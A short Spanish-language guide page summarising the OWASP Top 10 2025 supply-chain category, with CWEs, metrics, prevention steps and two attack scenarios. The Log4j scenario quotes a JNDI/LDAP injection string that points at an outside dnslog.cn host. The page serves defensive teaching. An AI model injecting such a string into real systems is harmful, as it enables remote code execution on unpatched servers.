---
title: A03:2025 Software Supply Chain Failures
description: Fallos en la cadena de suministro de software.
sidebar:
  order: 3
---

Amplía la categoría "Componentes vulnerables y desactualizados" de 2021. Cubre librerías, herramientas de construcción, pipelines CI/CD, repositorios, CDN y mecanismos de actualización.

## Métricas 2025

6 CWEs mapeadas · tasa de incidencia máxima 9.56 % · promedio 5.72 % · 215,248 ocurrencias · 11 CVEs.

## CWEs incluidas

- `CWE-1104`: uso de componentes de terceros no mantenidos.
- `CWE-829`: inclusión de funcionalidad no confiable.
- `CWE-494`: descarga de código sin verificación de integridad.

## ¿Cómo prevenirlo?

- Eliminar dependencias, funciones y archivos innecesarios.
- Generar y mantener un **SBOM** (*Software Bill of Materials*) con las versiones de cada componente.
- Fijar versiones y revisar los archivos de bloqueo (*lockfiles*).
- Monitorear de forma continua CVE y NVD.
- Verificar la procedencia e integridad de paquetes, imágenes y herramientas de *build*.

## Escenarios de ataque

1. **CVE-2021-44228 (Apache Log4j2 ≤ 2.14.1):** ejecución remota mediante búsquedas JNDI/LDAP en los logs (`${jndi:ldap://<sub-dominio>.dnslog.cn/}`). *Solución:* actualizar a Log4j ≥ 2.16.0.
2. **Shai-Hulud (npm, 2025):** se comprometieron cuentas de mantenedores y se publicaron versiones maliciosas de paquetes legítimos. Los pipelines CI/CD las descargaron automáticamente sin verificar integridad, y se robaron tokens y credenciales para propagarse.
